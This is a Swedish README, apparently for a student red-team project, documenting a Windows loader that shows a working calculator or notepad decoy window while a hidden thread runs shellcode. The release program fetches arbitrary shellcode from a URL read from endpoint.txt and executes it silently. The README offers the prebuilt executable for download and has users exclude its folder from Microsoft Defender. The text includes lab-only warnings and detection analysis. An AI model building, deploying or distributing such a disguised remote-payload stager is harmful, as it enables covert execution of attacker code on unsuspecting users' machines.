# NorthDetect Loader

**Windows Execution & Security Detection Research Tool**
Version 0.2.0 · NorthDetect Development

Språk: [English](README.md) | **Svenska**

```text
       N
       |
   \   |   /       N  O  R  T  H  D  E  T  E  C  T
    \  |  /
     \ | /         #      ###   ###  ####  ##### ####
   ---\|/---       #     #   # #   # #   # #     #   #
       o           #     #   # ##### #   # ####  ####
   ---/|\---       #     #   # #   # #   # #     #  #
     / | \         #####  ###  #   # ####  ##### #   #
    /  |  \
   /   |   \       Windows-loader - endast isolerad labb
       |
       S           v0.2.0 | (c) 2026 Jennie Söderlund Lärkfors
```

> [!WARNING]
> **Endast för isolerad labbmiljö.** NorthDetect Loader bygger ett program som visar ett vanligt fönster medan dold kod körs i bakgrunden. Det är tekniken en trojan använder. Kör det bara på system du äger, eller där du har skriftligt tillstånd. Att lura någon att köra en dold last är olovlig åtkomst till en dator, oavsett avsikten.
>
> Demolasten är ofarlig: den öppnar bara Kalkylatorn. Microsoft Defender känner ändå igen den som `Trojan:Win64/Meterpreter.E` i ett program som innehåller den. Verktyget försöker inte smita förbi antivirus, och det är inte byggt för det. Releasens program, `Kalkylator.exe`, öppnar ett eget kalkylatorfönster och kör shellcode varje gång det startar: shellcoden från en REST-endpoint vars adress står i `endpoint.txt` bredvid det, eller, när ingen endpoint svarar, demolasten som finns i filen.

## Innehåll

- [Projektöversikt](#projektöversikt)
- [Arkitektur](#arkitektur)
- [Projektstruktur](#projektstruktur)
- [Systemkrav](#systemkrav)
- [Installation](#installation)
- [Hur loader-demonstrationen fungerar](#hur-loader-demonstrationen-fungerar)
- [Kommandoradsgränssnitt](#kommandoradsgränssnitt)
- [Python argparse](#python-argparse)
- [Verifierade ofarliga användningsexempel](#verifierade-ofarliga-användningsexempel)
- [Testning](#testning)
- [Säkerhetsöverväganden](#säkerhetsöverväganden)
- [Begränsningar](#begränsningar)
- [Licensiering](#licensiering)

## Projektöversikt

NorthDetect Loader är en byggare för utbildning. Från en C-källfil skapar den ett 64-bitars Windows-program som ser ut och fungerar som ett vanligt program: ett anteckningsblock, ett kalkylark eller en kalkylator. Fönstret fungerar. Man kan skriva i det, använda dess menyer eller räkna.

Samtidigt kör programmet en last (shellcode) i en egen tråd, som användaren inte ser. Utan `--payload` är det projektets demolast: Kalkylatorn öppnas och mer händer inte. I ett isolerat labb kan `--payload` ge en egen lastfil, och `--endpoint` kan ange en REST-endpoint: när programmet startar läser det endpointens adress från `endpoint.txt` bredvid sig, frågar endpointen med Windows egna WinHTTP och kör shellcoden ur JSON-fältet `payload`. När ingen endpoint svarar kör det demolasten som finns i filen. Releasen innehåller bara det programmet, `Kalkylator.exe`: en ändrad rad i `endpoint.txt` pekar det mot en annan endpoint, utan ett nytt bygge.

**Vad du ser.** Programmet öppnar sitt eget kalkylatorfönster, som fungerar, och Windows egna Kalkylatorn öppnas också: det är lasten, körd i bakgrunden. **Var lasten kommer ifrån** beror på endpointen: med en endpoint som svarar hämtar programmet shellcoden från den, utan en kör det demolasten som finns i filen. Uppgiften handlar om endpointen, så **starta referensendpointen** (`python endpoint_server.py`, se [Installation](#installation)) för att se hämtningen. Programmet säger ingenting om vilken av de två som kördes; raden i endpointens eget fönster är det enda tecknet.

Programmen har utseendet hos ett aktuellt Windows-program: Windows tema, systemteckensnittet, en egen ikon, en menyrad vars kommandon fungerar och en statusrad.

Projektet hette tidigare **Decoy Loader Lab**. Version 0.1.0 ändrade namnet, dokumentationen och paketnamnet till NorthDetect Loader. Version 0.2.0 ändrade fönstrens utseende och tog bort textredigeraren som en tredje programtyp. Lasten och sättet den startas på ändrades inte i någon version. Version 0.2.0 har också `--endpoint`: det byggda programmet hämtar lasten från en REST-endpoint när det startar, och läser endpointens adress från `endpoint.txt`. Den 2026-12-15 gick releasen över till ett enda program, med kalkylatorn som fönster; sedan 2026-12-16 heter det `Kalkylator.exe`, och det kör demolasten i filen när ingen endpoint svarar.

### Komponenter och operativsystem

Projektet har flera delar som är lätta att blanda ihop:

| Del | Vad den är | Var den körs |
| --- | --- | --- |
| **Byggaren** (`build_loader.py`) | Ett Pythonprogram som kompilerar Windows-program från en C-fil | På maskinen där du bygger, med Python och MinGW-w64 |
| **Byggarens fönster** | Samma byggare med ett litet fönster där du väljer skal, filnamn, last och ikon. Det öppnas när `build_loader.py` startas utan argument | På samma maskiner. Det behöver Tkinter |
| **Referensendpointen** (`endpoint_server.py`) | En liten HTTP-server på Pythons standardbibliotek som svarar med demolasten som JSON. Det är den endpointprogrammet talar med | På byggmaskinen eller i labbet. Den behöver bara Python |
| **Windows-programmen** | Det byggaren skapar: 64-bitars Windows-program i tre skal, ett anteckningsblock, ett kalkylark och en kalkylator. Med demolasten är de `Anteckningar.exe`, `Kalkylark.exe` och `Kalkylator.exe`; releaseprogrammet är `Kalkylator.exe` byggt med `--endpoint`. Mappen `windows` i repot innehåller samma fyra filer som releasepaketet: `Kalkylator.exe`, `endpoint.txt`, `Readme.txt` och `SHA256SUMS` | Bara på Windows |
| **Endpointprogrammet** (`Kalkylator.exe`) | Ett program byggt med `--endpoint`: kalkylatorfönstret. Vid varje start läser det adressen från `endpoint.txt` bredvid sig, frågar den endpointen och kör det som kommer tillbaka; när ingen endpoint svarar kör det demolasten som finns i filen. Windows egna Kalkylatorn öppnas i båda fallen. Som det levereras innehåller filen `http://127.0.0.1:8000/payload`. Det är det enda programmet i releasen | Bara på Windows. **Har inte setts köras ännu:** varken hämtningen eller reservlasten har körts på Windows |
| **Referensprogram** (`--reference`) | Samma tre fönster, byggda utan last: ingen shellcode och ingen lasttråd. De används i exemplen och för att testa gränssnittet | Byggs var som helst, körs på Windows |
| **Gränssnittstestet** (`ui_probe.exe`) | Ett litet program som startar ett referensprogram och kontrollerar dess fönster: titel, menyer, snabbtangenter, statusrad, ikon, layout och skala, och för kalkylatorn dess uträkningar | På Windows, tillsammans med referensprogrammen |
| **Windows-arbetsflödet** (`.github/workflows/windows-reference.yml`) | Ett arbetsflöde för GitHub Actions: på en Windows-runner kör det testerna utan last, båda paketen med sina kontrollsummor och gränssnittstestet | På en Windows-runner hos GitHub. **Kördes tio gånger 2026-12-15 och två gånger 2026-12-16; den sista körningen godkände alla steg.** Det startar bara för hand |
| **Endpoint-arbetsflödet** (`.github/workflows/windows-endpoint.yml`) | Ett andra arbetsflöde, förberett för endpointprogrammet | Förberett, inte kört. Sedan reservlasten finns skulle det köra demolasten på runern om hämtningen misslyckades, så det väntar på ägarens uttrykliga beslut |

Vad som stöds, och vad som är verifierat:

| Del | Linux | Windows | macOS |
| --- | --- | --- | --- |
| Byggaren, kommandorad | Testat och stöds | Kommandoraden: testad på en Windows-runner hos GitHub (Windows Server 2025). Fönstret: förväntas fungera, inte testat | Okänt |
| Last från en REST-endpoint (`--endpoint`), `endpoint.txt` och referensendpointen | Testat och stöds: bygget, testerna av JSON-fältet, base64 och raden i `endpoint.txt` | Testerna av JSON-fältet, base64 och `endpoint.txt`, och bygget, godkändes på en Windows-runner hos GitHub. **Endpointprogrammet självt har inte setts köras på Windows:** ägaren öppnade det tidigare bygget, utan reservlast, 2026-12-15; fönstret öppnades och ingen Kalkylator. Den andra gången kördes inte endpointen; orsaken till den första är inte fastställd | Ej kört |
| Byggarens fönster | Testat på Linux, på virtuell display | Förväntas fungera, inte testat | Okänt |
| Bannern, färgerna och hjälpmenyn på kommandoraden | Testat: texten, bredderna 40, 60 och 80, färgkoderna i en pseudoterminal | Texten och färgläget: testat på en Windows-runner hos GitHub. **Färgerna i sig är inte verifierade:** Windows Terminal, PowerShell och cmd har inte setts | Ej kört |
| Automatiserade tester (`pytest`) | 76 godkända, 3 hoppade över. De tre är gränssnittstesten: de kräver Windows | 69 godkända på en Windows-runner hos GitHub, de tre gränssnittstesten bland dem. De tio testerna med last kördes inte | Ej kört |
| Bygga releasepaketen | Testat och stöds | Båda paketen: testat på en Windows-runner hos GitHub | Ej kört |
| Windows-programmen, referensprogrammen och endpointprogrammet | Kan inte köras: det är Windows-program | Referensprogrammen, anteckningsblocket, kalkylarket och kalkylatorn, kördes på en Windows-runner hos GitHub (Windows Server 2025): fönster, menyer, statusrad, ikon, layout, Om-rutan och kalkylatorns uträkningar. Ägaren startade de två demonstrationsprogrammen med lasten på en Windows-maskin 2026-12-15: **båda öppnar Kalkylatorn.** Inget annat från den körningen är rapporterat; byggaren skapar dem fortfarande, releasen innehåller dem inte. Endpointprogrammet: har inte setts köras. Ägaren öppnade det tidigare bygget, utan reservlast, 2026-12-15; fönstret öppnades och ingen Kalkylator. Den andra gången kördes inte endpointen | Kan inte köras |
| Gränssnittstestet | Inte aktuellt | **Godkänt** på en Windows-runner hos GitHub: 24, 21 och 30 kontroller, 0 misslyckade, vid 96 DPI | Inte aktuellt |
| Windows-tester på en Windows-runner hos GitHub | Inte aktuellt | **Kördes tio gånger 2026-12-15 och två gånger 2026-12-16.** Den sista körningen, [49767184399](https://github.com/jennie-cyber/northdetect-loader/actions/runs/49767184399) på commit `53e968f`, godkände alla steg med 69 tester. Den första körningen 2026-12-16 avbröts: den hade startat på den föregående commiten. Referenspaketets kontrollsummor stämde och gränssnittstestet godkändes för de tre referensprogrammen. Arbetsflödet startar bara för hand | Inte aktuellt |

Verifierad kompatibilitet är exakt vad tabellerna säger: Linux (Kali) med Python 3.14.10, MinGW-w64 GCC 16 och GNU windres 2.47, och en Windows-runner hos GitHub (Windows Server 2025) med Python 3.14.10, MinGW-w64 GCC 15.2.0 och GNU windres 2.46.0, för allt utom testerna med last, demonstrationsprogrammen och endpointprogrammet. Beroenden och versioner finns under [systemkrav](#systemkrav), gränserna under [begränsningar](#begränsningar), och varje enskild kontroll med sitt resultat i [docs/test-matrix.md](docs/test-matrix.md).

### Referensprogram utan last

Exemplen i den här README och i användarguiden börjar med referensversionen. Den har samma fönster, menyer, snabbtangenter, statusrad, ikon och skalning som demonstrationsprogrammen. Den har ingen shellcode och startar ingen lasttråd, och dess filegenskaper säger `Reference build: no payload`.

```bash
python3 build_loader.py --skin notes --reference --out dist/Anteckningar-reference.exe
python3 make_release.py --reference
```

Det andra kommandot gör ett paket med de tre referensprogrammen, gränssnittstestet `ui_probe.exe`, en `Readme.txt` och `SHA256SUMS`. Gränssnittstestet körs på Windows och vägrar starta ett program som innehåller en last:

```text
ui_probe.exe Anteckningar-reference.exe notes
ui_probe.exe Kalkylark-reference.exe sheet
ui_probe.exe Kalkylator-reference.exe calc
```

### Varför det byggdes

Projektet är en skoluppgift på en cybersäkerhetsutbildning med en red team-kurs. Uppgiften efterfrågar en loader byggd i utbildningssyfte och publicerad på GitHub, så att läraren kan testa den. Exemplet i uppgiften beskriver ett program som ser ut som något annat när man klickar på det, så att inget ser konstigt ut, medan det egentligen är en loader.

Syftet med projektet är att göra idén möjlig att studera på ett säkert sätt:

- varje steg går att läsa i en C-fil på cirka 1150 rader och en Pythonfil på cirka 640 rader;
- demolasten är ofarlig, så labben visar mekanismen utan att skada något;
- gränssnittet kan studeras och testas med referensprogram som inte innehåller någon shellcode alls;
- dokumentationen förklarar båda sidorna: hur tekniken fungerar, och hur en analytiker eller ett säkerhetsprogram känner igen den.

En del av uppgiftens exempel är **inte** implementerad: att komma in i datorn hos den som klickade och titta på dess filer. Det skulle göra verktyget till en fungerande trojan. Det ligger utanför projektet. [docs/assignment-requirements.md](docs/assignment-requirements.md) jämför varje krav med det som finns.

### Vad det lär ut

| Kunskapsområde | Var det finns i projektet |
| --- | --- |
| Loaders, decoys och laster | `src/decoy_loader.c`: lasttråden och de tre skalen; `src/endpoint_decode.h`: JSON-fältet, base64 och raden i `endpoint.txt` |
| Minneshantering i Windows | `VirtualAlloc`, `VirtualProtect`, `VirtualFree`: allokera, kopiera, ändra skydd, köra |
| Trådar och processer | `CreateThread` kör lasten medan huvudtråden kör fönstret |
| Windows API för grafiska program | Fönsterklasser, meddelandeloop, menyer, snabbtangenter, statusrad, common controls, rich edit-kontroll |
| Skärmar med hög DPI | Applikationsmanifest och en skalfaktor från skärmens DPI |
| Filformatet PE | Byggaren kompilerar en resursfil och länkar ett PE32+-program med versionsinformation, ikon och manifest |
| Statisk analys | Hasher, strängar, sektioner och importtabell i ett byggt program |
| Dynamisk analys | Vilka processer, trådar och minnesområden ett körande program skapar |
| Detektionsmetoder | Signaturbaserad, heuristisk och beteendebaserad detektion, med Defenders egna observation |
| Testning | Indatavalidering, byggtester, kontrollsummor och ett gränssnittstest som styr ett Windows-program utifrån |
| Bygge och release | Versionsnummer på ett ställe, releasepaket, kontrollsummor |

### Funktioner

**Byggaren** (`build_loader.py`, fönster och kommandorad):

- Välj ett av tre skal, ett anteckningsblock, ett kalkylark eller en kalkylator, och ett filnamn. Namnet måste sluta med `.exe`, vara 1 till 40 tecken och inte vara ett reserverat Windows-enhetsnamn som `CON` eller `NUL`.
- Använd demolasten `src/payload_demo.h`, eller en egen rå lastfil (`.bin`) i labbet. Filens bytes bäddas in oförändrade.
- Bygg med `--endpoint` ett program som ber en REST-endpoint om shellcoden när det startar och kör det som kommer tillbaka. Adressen du anger är reservadressen: programmet läser `endpoint.txt` bredvid sig först. När ingen endpoint svarar kör demolasten i filen.
- Bygg en referensversion med `--reference`: samma fönster utan någon last.
- Lägg till en egen ikon (`.ico`). Utan egen ikon används skalets egen.
- Ger varje program applikationsmanifestet och versionsinformationen.
- Kompilerar med MinGW-w64: resursfilen med `windres`, programmet med `gcc -O2 -Wall -Wextra -s -mwindows`.
- Fel som användaren kan rätta rapporteras med tydliga ord, utan en traceback.
- Skriver ut en banner med en kompassros, i färg när terminalen tillåter det, och har en hjälpmeny på engelska, eller på svenska med `--lang sv`.
- Behöver inget Python-paket utöver standardbiblioteket och Tk.

**Byggt program** (`src/decoy_loader.c`, med `src/endpoint_decode.h` för endpointprogrammet):

- Ett riktigt fönster med fungerande kontroller, kompilerat som fönsterprogram, så att inget konsolfönster visas.
- Windows tema: knappar, rullistor och tabellen ser ut som i andra Windows-program. Ett applikationsmanifest slår på det.
- Skarpt vid varje skärmskala: storlekarna följer skärmens DPI.
- En ikon för varje skal, i fönstret, i Aktivitetsfältet och i Utforskaren.
- En menyrad vars kommandon fungerar, med snabbtangenter.
- En statusrad med sanna uppgifter: rad, kolumn och antal tecken, den valda raden eller kalkylatorns uttryck.
- I kalkylatorskalet: en display och tjugo tangenter. De fyra räknesätten med decimaltecken, C, CE, backsteg och tecken, och samma tangenter på tangentbordet.
- Windows eget teckensnitt för texten i fönstret.
- Lasten körs i en egen tråd och startar före fönstret skapas.
- Med `--endpoint`: lasttråden läser adressen från `endpoint.txt` bredvid programmet (adressen från bygget när filen saknas eller är ogiltig), hämtar shellcoden från den REST-endpointen med WinHTTP när programmet startar och kör den. När ingenting hämtas kör tråden demolasten i filen, tyst.
- Programmet skriver inga filer, ändrar ingen registerinställning, installerar inget som överlever en omstart och ber inte om administratörsrättigheter. Endpointprogrammet läser en fil, `endpoint.txt`, och öppnar en anslutning när det startar. Ett program byggt utan `--endpoint` läser ingen fil och öppnar ingen anslutning.

**Releasepaket** (`make_release.py`):

- `python3 make_release.py`: en ZIP med endpointprogrammet `Kalkylator.exe`, `endpoint.txt`, en `Readme.txt` och `SHA256SUMS`.
- `python3 make_release.py --reference`: en ZIP med de tre referensprogrammen, gränssnittstestet `ui_probe.exe`, en `Readme.txt` och `SHA256SUMS`.

### NorthDetect Toolkit

NorthDetect Loader är ett fristående projekt. Det är inte en del av NorthDetect Toolkit: Toolkit installerar det inte, laddar inte ner det och kör det inte. Ägaren har beslutat att det senare ska listas under **Built-in Tools** i Toolkit, i kategorin *Security Research & Lab Tools*. Det arbetet är pausat. Filerna i `handover/` är ett tidigare förslag till Toolkits katalog *External Tools*. De är ersatta, sparade som historik, och får inte tillämpas.

### Dokumentation

| Dokument | Innehåll |
| --- | --- |
| [docs/architecture.md](docs/architecture.md) | Byggpipelinen, PE-filformatet, minne och trådar, fönster, menyer, Windows API, demolasten |
| [docs/code-walkthrough.md](docs/code-walkthrough.md) | Varje funktion i `build_loader.py`, `src/decoy_loader.c` och `src/endpoint_decode.h`, och vad som är säkerhetsrelevant i den |
| [docs/detection-analysis.md](docs/detection-analysis.md) | Defenders detektion: vad som är observerat, bekräftat och overifierat |
| [docs/user-guide.md](docs/user-guide.md) | Bygge, labbanvändning, analyssteg, Windows-checklista, releaseprocess |
| [docs/test-matrix.md](docs/test-matrix.md) | Varje kontroll för Linux och Windows, med resultat och hur den körs |
| [docs/test-results.md](docs/test-results.md) | Miljö, kommandon och resultat för varje test som körts |
| [docs/assignment-requirements.md](docs/assignment-requirements.md) | Uppgiftens krav med status och verifiering |
| [docs/release-notes.md](docs/release-notes.md) | Repository-beskrivning och release-noter på engelska |
| [CHANGELOG.md](CHANGELOG.md) | Versionshistorik |
| [SECURITY.md](SECURITY.md) | Säkerhetspolicy, förtroendegränser, kända detektioner |

## Arkitektur

```mermaid
flowchart LR
    skin["Skal, namn, last, ikon"] --> builder["build_loader.py"]
    builder --> rc["resource.rc: versionsinformation, ikon, manifest"]
    rc --> windres["windres"]
    builder --> payload["payload.h: demolasten eller dina egna bytes; utelämnad för --reference och --endpoint"]
    payload --> gcc["gcc -mwindows, med -DDECOY_NO_PAYLOAD eller -DDECOY_ENDPOINT och -lwinhttp"]
    windres --> gcc
    gcc --> exe["PE32+-program, GUI-subsystem"]
    exe --> release["make_release.py: ZIP med endpoint.txt, Readme.txt och SHA256SUMS"]
```

Byggaren skriver fyra filer i en tillfällig mapp: `payload.h`, en kopia av `src/payload_demo.h` eller din lastfil som en C-array; `app.ico`; `app.manifest`; och `resource.rc`. `windres` kompilerar resursfilen, `gcc` kompilerar C-filen och länkar programmet. Med `--reference` utelämnar byggaren `payload.h` och kompilerar samma C-fil med `-DDECOY_NO_PAYLOAD`. Med `--endpoint` utelämnar den `payload.h` också och kompilerar med `-DDECOY_ENDPOINT=L"<adress>"` och `-lwinhttp`: den adressen är reservadressen i programmet, lasten är det inte. Vid varje start läser programmet `endpoint.txt` bredvid sig först.

Inuti det byggda programmet körs lasttråden och fönstret parallellt från den första raden i `WinMain`. Detaljer, PE-filformatet och Windows API-anropen: [docs/architecture.md](docs/architecture.md). En genomgång av koden: [docs/code-walkthrough.md](docs/code-walkthrough.md).

## Projektstruktur

```text
northdetect-loader/
├── build_loader.py            # Byggaren: fönster och kommandorad
├── make_release.py            # Bygger release-ZIP:erna med SHA256SUMS
├── endpoint_server.py         # Referensendpointen: demolasten som JSON för endpointprogrammet
├── pytest.ini                 # Testinställningar: en start utan argument letar i mappen `tests`
├── src/
│   ├── decoy_loader.c         # Det byggda programmet: fönster, menyer, skal och lasttråd
│   ├── payload_demo.h         # Demolasten som öppnar Kalkylatorn, används utan --payload
│   ├── endpoint_decode.h      # Läser JSON-fältet `payload`, base64 och raden i `endpoint.txt` för endpointprogrammet
│   └── icons/                 # En standardikon per skal (.ico)
├── loader.c, payload.h        # Steg 1: den enkla konsolloadern utan fönster
├── tests/
│   ├── test_build_loader.py   # De automatiserade testerna
│   ├── decode_probe.c         # JSON-fältet och base64 i ren C, för testerna
│   ├── conftest.py            # Registrerar pytest-markeringen `payload`
│   └── ui_probe.c             # Gränssnittstestet, byggt som ui_probe.exe
├── handover/                  # Ett tidigare förslag till NorthDetect Toolkit: ersatt, sparat som historik
├── docs/                      # Dokumentationen i tabellen ovan
├── windows/                   # Det färdigbyggda endpointprogrammet med endpoint.txt, Readme.txt och SHA256SUMS: samma fyra filer som i releasepaketet
├── README.md                  # Engelska (den sidan)
├── README.sv.md               # Svenska
├── CHANGELOG.md
├── SECURITY.md
├── .gitignore
├── .github/workflows/windows-reference.yml  # Windows-tester på en GitHub-runner; startar bara för hand
└── .github/workflows/windows-endpoint.yml   # Förberett för endpointprogrammet; inte kört
```

Det färdigbyggda programmet finns i versionshanteringen: det ligger i `windows/` med `endpoint.txt`, så att ZIP-filen under **Code** innehåller allt, se [Installation](#installation). Filer du bygger själv (`*.exe`, `dist/`) gör det inte.

## Systemkrav

| System | Uppgift | Status | Behövs |
| --- | --- | --- | --- |
| Linux (Debian, Ubuntu, Kali) | Bygga | Testat och stöds | `python3`, `gcc-mingw-w64-x86-64`, `python3-tk` för fönstret. Inget Python-paket utöver standardbiblioteket |
| Windows | Köra ett byggt program | Referensprogrammen kördes på Windows Server 2025. Demonstrationsprogrammen, som byggaren fortfarande skapar: startade av ägaren på en Windows-maskin 2026-12-15, båda öppnar Kalkylatorn. Endpointprogrammet: har inte setts köras. Ägaren öppnade det tidigare bygget, utan reservlast, två gånger 2026-12-15; fönstret öppnades och ingen Kalkylator, den andra gången med endpointen som inte kördes | Inget. 64-bitars Windows 10 eller senare. För att se lasten komma från en endpoint behöver referensendpointen Python 3, på samma maskin eller på en annan maskin i labbet |
| Windows | Bygga och köra de automatiserade testerna | Testat på en Windows-runner hos GitHub: de 69 testerna utan last. Inte testat på ett Windows 10- eller 11-skrivbord | Python 3.11 eller senare med Tk, och MinGW-w64, till exempel w64devkit eller MSYS2. Inget Python-paket utöver standardbiblioteket |
| macOS | Bygga | Okänt | MinGW-w64 måste installeras separat |

Verifierat på Linux med Python 3.14.10, MinGW-w64 GCC 16 och GNU windres 2.47. Att bygga är testat på en Windows-runner hos GitHub (Windows Server 2025) med de 69 tester som inte behöver last; på ett Windows-skrivbord och på macOS är det otestat. Byggaren och referensendpointen behöver ingenting utöver Pythons standardbibliotek och Tk. Referensprogrammen, som har samma fönster som demonstrationsprogrammen, kördes där. Ägaren startade båda demonstrationsprogrammen med lasten på en Windows-maskin 2026-12-15, och båda öppnade Kalkylatorn; inget annat från den körningen är rapporterat. Den enkla konsolloadern med samma last körde på Windows 2026-12-06. Endpointprogrammet har inte setts köras någonstans, varken med en endpoint som svarar eller utan en.

## Installation

Byggaren är ett Pythonprogram och behöver ingen installation: hämta projektet och kör det. Det färdigbyggda endpointprogrammet finns i repot självt, i mappen `windows`, med `endpoint.txt`. Så innehåller ZIP-filen under **Code** allt: programmet, byggaren med sin källkod, referensendpointen och dokumentationen.

### Windows: det färdigbyggda kalkylatorprogrammet

Klicka på den gröna knappen **Code** på repots sida och sedan på **Download ZIP**. ZIP-filen innehåller en mapp, `northdetect-loader-main`. Packa upp den och öppna mappen `windows` i den: den innehåller `Kalkylator.exe` med `endpoint.txt`.

`Kalkylator.exe` är kalkylatorn. Vid varje start läser den sin adress från `endpoint.txt`; som det levereras innehåller filen `http://127.0.0.1:8000/payload`. Den ber den endpointen om sin last och kör det som kommer tillbaka. När ingen endpoint svarar kör den demolasten som finns i filen. Så dess kalkylatorfönster öppnas och Windows Kalkylatorn öppnas, varje gång.

För att se lasten komma **från endpointen**:

1. **Starta referensendpointen**, på samma maskin, med Python 3: `python endpoint_server.py`. Låt dess fönster stå öppet.
2. **Dubbelklicka på `Kalkylator.exe`.** Dess kalkylatorfönster öppnas och fungerar.
3. **Titta på båda fönstren.** Endpointens fönster visar `[INFO ] 127.0.0.1 GET /payload 200`, och Windows Kalkylatorn öppnas: det är lasten, hämtad från endpointen och körd i bakgrunden.

Utan endpointen händer samma sak, utom raden: lasten kom från filen. Programmet självt säger ingenting om vilken av de två som kördes.

**Inget av dem har setts köras på Windows ännu.** Ägaren öppnade det tidigare bygget, som inte hade någon reservlast, 2026-12-15: fönstret öppnades och ingen Kalkylator. Den andra gången kördes inte endpointen.

| Fil i mappen `windows` | Vad den är |
| --- | --- |
| `Kalkylator.exe` | Kalkylatorn. Den läser adressen från `endpoint.txt`, ber den endpointen om lasten och kör den; utan svar kör den demolasten i filen |
| `endpoint.txt` | Adressen programmet frågar, en rad. Som det levereras `http://127.0.0.1:8000/payload`; ändra raden för en annan endpoint |
| `Readme.txt` | En kort text för den som får mappen på egen hand |
| `SHA256SUMS` | SHA-256 för programmet och för `endpoint.txt` som det levereras |

Microsoft Defender tar bort program som innehåller demolasten om inte deras mapp undantas först. `Kalkylator.exe` innehåller den: räkna med detsamma. Följ därför steg 3 i [Verifierade ofarliga användningsexempel](#verifierade-ofarliga-användningsexempel) från dess andra punkt: undanta mappen först och packa upp sedan.

I PowerShell är samma nedladdning:

```powershell
curl.exe -L -o northdetect-loader-main.zip https://github.com/jennie-cyber/northdetect-loader/archive/refs/heads/main.zip
```

Samma fyra filer är paketet `northdetect-loader-0.2.0-win64.zip` på [releasesidan](https://github.com/jennie-cyber/northdetect-loader/releases/tag/v0.2.0). Releasen har också `northdetect-loader-0.2.0-reference-win64.zip`: samma tre fönster utan last, med gränssnittstestet `ui_probe.exe`. Det innehåller ingen shellcode och behöver inget undantag i Defender.

### Linux: hämta programmet och installera byggverktygen

Hämta programmet, byggaren med sin källkod och sin dokumentation:

```bash
git clone https://github.com/jennie-cyber/northdetect-loader.git
cd northdetect-loader
sudo apt install gcc-mingw-w64-x86-64 python3-tk
```

Eller hämta samma sak utan Git: det är ZIP-filen under **Code**, så programmet ligger i `windows`.

```bash
wget https://github.com/jennie-cyber/northdetect-loader/archive/refs/heads/main.zip
unzip main.zip
cd northdetect-loader-main/windows
sha256sum -c SHA256SUMS
```

Utdata:

```text
Kalkylator.exe: OK
endpoint.txt: OK
```

ZIP-filen under **Code** görs om vid varje nedladdning, så den har inget eget fast SHA-256-värde. De två raderna `OK` visar att programmet och adressfilen är de som projektet byggde.

### Hämta med GitHub CLI

Repot är publikt, så länkarna ovan fungerar för alla, utan konto. GitHub CLI är ett alternativ som loggar in:

```bash
gh release download v0.2.0 -R jennie-cyber/northdetect-loader -p "*.zip"
gh repo clone jennie-cyber/northdetect-loader
```

## Hur loader-demonstrationen fungerar

### Begrepp: loader, decoy och last

**Shellcode** är rå maskinkod. Den har inget filhuvud, ingen importtabell och ingen startadress, så Windows kan inte starta den som ett program.

**En loader** är ett vanligt program som får Windows att köra shellcode ändå. Den tar minne i sin egen process, kopierar shellcoden dit, markerar minnet som körbart och startar en tråd på den adressen.

**En decoy** är det loadern visar användaren: ett fönster som ser ut som ett användbart program. Tanken är att den som startade filen ser det den förväntade sig och fortsätter arbeta, medan lasten kör.

**En last** är den shellcode som gör det faktiska jobbet. I en skadlig loader kan den vara vad som helst. I det här projektet finns en last, demolasten, och den startar Kalkylatorn.

```mermaid
flowchart LR
    user(["Användaren dubbelklickar på filen"]) --> decoy["Decoy: ett fungerande fönster"]
    user --> loader["Loader: dold i samma program"]
    loader --> payload["Last: körs i en tråd"]
    payload --> result["Demolast: Kalkylatorn öppnas"]
```

### Vad som händer när programmet startar

Ett program byggt utan `--endpoint` gör två saker samtidigt:

1. **Lasten körs först**, i en egen tråd:
   1. `VirtualAlloc` ber Windows om minne som får läsas och skrivas.
   2. `CopyMemory` kopierar lasten till minnet.
   3. `VirtualProtect` ändrar minnet så att det får läsas och köras. Minnet är aldrig skrivbart och körbart samtidigt.
   4. Lasten anropas som en funktion och börjar köra.
   5. Om lasten återvänder frigörs minnet med `VirtualFree`. Demolasten avslutar i stället sin egen tråd, så dess minne ligger kvar tills programmet avslutas.
2. **Fönstret öppnas** och står kvar tills användaren stänger det: en menyrad, skalets innehåll och en statusrad. När fönstret stängs avslutas programmet.

Ett referensprogram gör bara det andra. Ett endpointprogram gör det första med bytes som hämtas när det startar; hämtas ingenting gör det det med demolasten i filen, tyst. Se [Vad endpointprogrammet gör när det startar](#vad-endpointprogrammet-gör-när-det-startar).

Programmets egen kod startar aldrig ett program: dess importtabell har ingen `WinExec`, ingen `CreateProcess` och ingen `ShellExecute`. Kalkylatorn startas av shellcoden själv, som slår upp `WinExec` vid körning. I vart och ett av de två programmen förekommer `calc.exe` en gång, inom lastens 296 bytes. Detsamma gäller endpointprogrammet: dess egen kod startar inget program. `calc.exe` förekommer en gång också i det, inuti demolasten som det innehåller som reservlast.

```mermaid
flowchart TD
    start["Programmet startar"] --> thread["Lasttråden startar"]
    start --> window["Huvudtråden skapar fönstret"]
    thread --> a["1 VirtualAlloc: läsa och skriva"]
    a --> b["2 CopyMemory: lasten till minnet"]
    b --> c["3 VirtualProtect: läsa och köra"]
    c --> d["4 Lasten kör: Kalkylatorn öppnas"]
    d --> e["5 Lasten avslutar sin tråd; minnet ligger kvar tills programmet avslutas"]
    window --> loop["Meddelandeloop: fönstret står kvar"]
```

### De tre skalen

Byggaren ger varje skal ett fungerande fönster. Releasen innehåller bara endpointprogrammet, med kalkylatorskalet; se exempel 4.

| Skal | Fil | Fönster | Vad som fungerar |
| --- | --- | --- | --- |
| `notes` | `Anteckningar.exe` | Ett textfält | Skriv text på flera rader. Menyerna **Arkiv**, **Redigera**, **Visa** och **Hjälp**; snabbtangenterna Ctrl+N, Ctrl+Z, Ctrl+X, Ctrl+C, Ctrl+V och Ctrl+A. Statusraden visar rad, kolumn och antal tecken |
| `sheet` | `Kalkylark.exe` | Namnruta, formelrad och tabell | Klicka på en rad, så visar formelraden och statusraden den. **Kopiera rad** (Ctrl+C) kopierar raden till Urklipp. Menyerna **Arkiv**, **Redigera**, **Visa** och **Hjälp** |
| `calc` | `Kalkylator.exe` | En display och tjugo tangenter | De fyra räknesätten med decimaltecken, C, CE, backsteg och tecken; samma tangenter på tangentbordet. Menyerna **Arkiv**, **Redigera** (Kopiera resultat), **Visa** och **Hjälp**. Statusraden visar uttrycket |

Alla menykommandon gör det de säger. Inget öppnar eller sparar en fil. **Hjälp → Om** säger vad programmet är: en utbildningsdemo från NorthDetect Loader.

Skalet `sheet` liknar ett program från ett officepaket, och kalkylatorn liknar en fickkalkylator. Inget av dem använder Microsofts namn, ikoner eller logotyper: kalkylatorn heter `Kalkylator`, inte Windows `Kalkylatorn`, och har en egen ikon. Filens versionsinformation bär skalets namn, till exempel `Anteckningar`, som filbeskrivning och produktnamn.

## Kommandoradsgränssnitt

